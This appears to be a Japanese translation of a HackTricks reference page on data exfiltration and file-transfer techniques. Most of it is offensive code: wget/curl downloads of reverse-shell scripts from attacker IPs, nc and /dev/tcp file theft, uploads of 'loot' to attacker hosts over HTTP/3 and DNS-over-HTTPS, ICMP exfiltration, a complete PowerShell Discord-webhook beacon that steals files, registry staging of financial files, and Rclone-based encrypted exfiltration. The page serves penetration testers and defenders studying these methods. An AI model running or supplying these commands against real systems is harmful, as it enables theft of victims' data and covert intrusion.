# <span class="translation-source-anchor" id="exfiltration"></span>情報持ち出し

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> `C:\Users\Public` に戦利品をステージングし、正規のバックアップを装って Rclone で持ち出す一連の手順の例については、以下のワークフローを確認してください。

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>情報持ち出しに悪用される、一般に許可リストに登録されているドメイン

悪用可能な、一般に許可リストに登録されているドメインを見つけるには、[https://lots-project.com/](https://lots-project.com/) を確認してください。

## <span class="translation-source-anchor" id="copypaste-base64"></span>Base64のコピー＆ペースト

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>ファイルをアップロード

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**GETとPOST（ヘッダーも）を出力するSimpleHttpServer**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Pythonモジュール [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**HTTPSサーバー**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

送信トラフィックの制御が従来の **TCP/443** の検査に合わせて調整されている一方で、**UDP/443** に対しては緩やかな場合、**HTTP/3** を強制することで、転送を TLS-over-TCP ではなく **QUIC** 経由に切り替えられます。攻撃者側のエンドポイントは、ネイティブの HTTP/3 サポートを備えている必要があります（たとえば、すでに `Alt-Svc: h3` を通知しているリバースプロキシやアップロードエンドポイント）。

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

2025年の研究論文（QUIC-Exfil）は、QUICの暗号化されたヘッダーと動的なアドレス変更により、ファイアウォールレベルでのデータ流出検知がTLSやDNSベースのチャネルより困難になる可能性があることを明らかにし、サーバー優先アドレス方式を実証しました。この方式では、データ流出をサーバー側の接続移行に見せかけます。<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>事前署名済み／委任型オブジェクトストレージへのアップロード

有効期間の短い **署名付きURL** を発行または取得できれば、被害者側で必要なのは通常のHTTPSクライアントだけです。これにより、ホストにクラウドSDKや長期間有効な認証情報をインストールせずに済みます。<sup>[[8]](#references)</sup> また、一般的なオブジェクトストレージのトラフィックに紛れ込ませることもできます。

**Linux / macOS（AWS S3の事前署名済み `PUT`）**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell（AWS S3 の事前署名付き `PUT`）**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**Azure Blob の SAS URL**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

メモ:
- 事前署名付きURL / SASトークンは通常、**パス**、**HTTPメソッド**、**有効期限**の範囲を指定します。<sup>[[8]](#references)[[10]](#references)</sup>
- Azure Blob の `Put Blob` では、`x-ms-blob-type: BlockBlob` が必須です。<sup>[[10]](#references)</sup>
- このパターンは、`curl`、`Invoke-WebRequest`、または生のHTTPS `PUT` を実行できるカスタムインプラントでうまく機能します。

### goshs

[goshs](https://github.com/patrickhener/goshs) は、`python3 -m http.server` に代わる単一バイナリです。<sup>[[4]](#references)</sup>
アップロード、ダウンロード、WebDAV、SFTP、SMB、TLS、認証、共有リンク、OOBコラボレーション機能（DNS、SMTP、NTLMハッシュのキャプチャ）をサポートしています。<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>C2とデータ窃取のためのWebhooks（Discord/Slack/Teams）

Webhooksは、JSONと任意のファイルパーツを受け付ける書き込み専用のHTTPSエンドポイントです。信頼されたSaaSドメインへの通信は一般に許可されており、OAuth/APIキーも不要なため、手軽なビーコン送信やデータ窃取に役立ちます。<sup>[[5]](#references)[[6]](#references)</sup>

主なポイント:
- エンドポイント: Discordでは https://discord.com/api/webhooks/<id>/<token> を使用します
- payload_jsonという名前のパートに {"content":"..."} を含め、任意のファイルパートをfileという名前で追加して、POST multipart/form-dataを送信します。
- オペレーターのループパターン: 定期的なビーコン送信 -> ディレクトリの偵察 -> 対象を絞ったファイルの窃取 -> 偵察結果のダンプ -> スリープ。HTTP 204 NoContent/200 OKで配信を確認します。

PowerShell PoC（Discord）:

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

注:
- 同様のパターンは、受信 Webhook を使用する他のコラボレーションプラットフォーム（Slack/Teams）にも適用できます。URL と JSON スキーマを適宜調整してください。
- Discord Desktop のキャッシュアーティファクトと Webhook/API の復元に関する DFIR については、以下の関連ページを参照してください。<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>戻りチャネルとしてのレジストリアーティファクト

コードがすでにビルドワーカーまたはドキュメントワーカー上で実行されており、パッケージレジストリへの認証が可能な場合、レジストリ自体を戻りチャネルとして利用できます。GemStuffer の例の1つでは、取得した応答ファイルを含む**新しい gem**をビルドし、RubyGems の `/api/v1/gems` を介したプッシュを試みました。もう1つの例では、取得した応答を `README.md` に書き込み、その `.yardopts` ローダーを削除してから、**同じ gem の新しいバージョン**の公開を試みました。これはインストール時のフックとは異なり、有効な公開用認証情報とレジストリへのアウトバウンドアクセスが必要です。<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

2つ目の手法では、レジストリの**Webhook 設定をストレージとして**使用し、アウトバウンドコールバックとしては使用しませんでした。応答を zlib で圧縮し、URL セーフな Base64 エンコードを施してパディングを削除し、最大220文字の番号付き URL セグメントに分割しました。Webhook の管理権限を持つキーを使用すると、`POST /api/v1/web_hooks` は `gem_name` と `url` を受け付け、`GET /api/v1/web_hooks.json` はそのアカウントに保存された URL の一覧を返します。番号付きセグメントと終端マーカーにより、認可された読み手はデータを再構成できます。この例の `example.com` ホストは保存された値の中の単なるプレースホルダーであり、C2 エンドポイントが機能していることや、配信に成功したことを示すものではありません。<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

初期の [YARD `.yardopts` 実行経路](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds)では、レジストリ経由のチャネルは実行後にのみ可能となります。`POST` の成功、または後から読み取り可能になったアーティファクトは別途確認する必要があります。引用されたサンプルが主に示しているのは、公開と登録の試行です。<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>ステージングと返送のための Windows レジストリ値

Windows ホスト上でコードを実行でき、HKLM キーへの書き込み権限がある場合、個別のファイルではなく `REG_SZ` 値にファイル内容をステージングできます。報告されたワークフローでは、PowerShell が拡張子とサイズに基づいて最大 40 個のファイルを選択し、Base64 エンコードしたうえで、各ファイルの元のパスとエンコードされた内容を `HKLM:\SOFTWARE` 配下の番号付き値に保存しました。また、件数を示す値も書き込みました。これは**ローカルでのステージング**であり、レジストリ自体による持ち出しではありません。この報告では、別途 SMB 経由でのコピーと HTTP アップロードが説明されています。<sup>[[15]](#references)</sup>

同じ報告では、DCOM/CIM 経由で実行され、`HKLM\SOFTWARE\VC31` から結果を返すために Remote Registry を使用した、別個のバックアップ認証情報の試行についても説明されています。その結果は不明でした。以下の簡略化された例は、先行するその返送経路ではなく、財務ファイルをステージングするパターンを示しています。<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

値の名前は任意です。このパターンでは、エンコード後のサイズを確認する**前に**カウンターが増加します。報告されたスクリプトでは、書き込みエラーも無視されていました。そのため、`FINCOUNT` が記録するのは検討対象となったファイルであり、実際に書き込まれた値とは限りません。実際に存在する値を確認してください。<sup>[[15]](#references)</sup> 別の戻り値取得経路については、[ImpacketによるWMI出力の取得](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval)を参照してください。

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone（クラウド／オブジェクトストレージへの情報流出）

現代の攻撃者は、**盗み出したデータをローカルに一時保存**してから、[Rclone](https://rclone.org/)を使い、転送を通常のバックアップや同期ジョブに見せかけることがよくあります。実用的なパターンは次のとおりです。

1. 通常のリモート（`s3`、`webdav`、`drive`、`mega`、...）
2. **コンテンツとファイル名をクライアント側で暗号化する**ための`crypt`ラッパー
3. プロバイダーがオブジェクトサイズを制限している場合、またはより小さな単位でアップロードしたい場合に使う、任意の`chunker`ラッパー

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- `crypt` はファイルの内容と名前の両方を暗号化できます。<sup>[[3]](#references)</sup>
- `chunker` は大きなファイルを透過的に分割し、ダウンロード時に再構成します。<sup>[[11]](#references)</sup>
- `rclone.conf` は `crypt` のシークレットを**難読化**した形式で保存しますが、保存時の強力な保護ではありません。<sup>[[3]](#references)</sup> 短期間の操作では、専用の一時設定ファイルを使用し、後で削除することをおすすめします。より長く保持する必要がある場合は、`rclone.conf` をそのままディスク上に置くのではなく、暗号化された設定の取り扱い（`RCLONE_CONFIG_PASS` / `--password-command`）をおすすめします。<sup>[[11]](#references)</sup>
- 対象がすでに **OneDrive**、**Google Drive**、または **Dropbox** と同期している場合、同期対象ディレクトリに戦利品をコピーすれば、新たな転送バイナリを配置する代わりに、すでに承認済みのクライアントを便乗して利用できます。

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>FTPサーバー（python）

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>FTPサーバー（NodeJS）

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>FTPサーバー（pure-ftp）

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>**Windows** クライアント

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

サーバーとしての Kali

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

または **sambaを使って** SMB共有を作成する：

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) は、SMB 経由でファイルを提供し、接続してきたクライアントから NTLM ハッシュを取得する、単一バイナリで動作する代替ツールです。<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

攻撃者は SSHd を実行している必要があります。

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

被害者がSSHを利用できる場合、攻撃者は被害者側のディレクトリを攻撃者側にマウントできます。

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>被害者からファイルをダウンロードする

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>被害者にファイルをアップロードする

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

**@BinaryShadow\_** に感謝

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>HTTPS経由のDNS（DoH）

従来のUDP/53 DNSが通信量の多さから目立ったり、ブロックされたりしていても、外向きのHTTPS通信が広く許可されている場合は、一般的なDNSラベルを使ったデータ窃取のパターンを、公開リゾルバーへの**DoH**リクエスト内に包み込むことができます。各ラベルはDNSの63バイト制限を大幅に下回る長さにし、Base32のようなDNSで安全に使える文字セットを使用してください。

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

`exf.attacker.tld` の権威 DNS サーバーで、クエリを数値プレフィックス順に並べ替え、Base32 ストリームを再構築します。これにより、従来の UDP/53 DNS ではなく、リゾルバーへの HTTPS 内で転送できます。<sup>[[2]](#references)</sup>

双方向 DNS トンネル用ツール（`iodine`、`dnscat2` など）の詳細については、[トンネリングのページ](tunneling-and-port-forwarding.md)を確認してください。

## **SMTP**

SMTP サーバーにデータを送信できる場合は、python でデータを受信するための SMTP を作成できます:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) は、OOB データ窃取のシナリオでメールのコールバックを受け取るために、簡易 SMTP サーバーをすばやく起動できます。<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

受信したメールやコールバックは、ターミナル出力に直接表示されます。
完全なOOBカバレッジを実現するため、DNSコールバックサーバーと組み合わせることができます:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

XP および 2003 ではデフォルトで利用できます（その他の環境では、インストール時に明示的に追加する必要があります）

Kali で **TFTP サーバーを起動**します:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Python製TFTPサーバー:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

**被害者**でKaliサーバーに接続します。

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

PHPのワンライナーでファイルをダウンロードする:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**被害者**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

`debug.exe` プログラムでは、バイナリを検査できるだけでなく、**16進数からバイナリを再構築する機能**も利用できます。つまり、バイナリの16進数表現を指定すると、`debug.exe` はバイナリファイルを生成できます。ただし、debug.exe で組み立てられるファイルのサイズは最大64 kbという**制限がある**点に注意してください。<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

次に、テキストを Windows シェルにコピーして貼り付けると、nc.exe というファイルが作成されます。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Windowsへのファイル転送](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS - DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Rclone `crypt` バックエンド](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [C2としてのDiscordと、キャッシュに残された証拠](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord Webhooks – Webhookの実行](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord Forensic Suite（キャッシュパーサー）](https://github.com/jwdfir/discord_cache_parser)
- [8] [署名付きURLを使用したオブジェクトのアップロード - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: データ窃取攻撃を実行するためのQUICのサーバー優先アドレス機能の悪用](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob（REST API）- Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Rcloneドキュメント](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – RubyGemsとRubyDocの調査](https://www.rubyhack.ai/)
- [13] [JFrog Security Research – GemStufferの分析](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [RubyGems.org API – gemおよびwebhookのメソッド](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM、ヨーロッパの学校を襲う](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)

{{#include ../banners/hacktricks-training.md}}
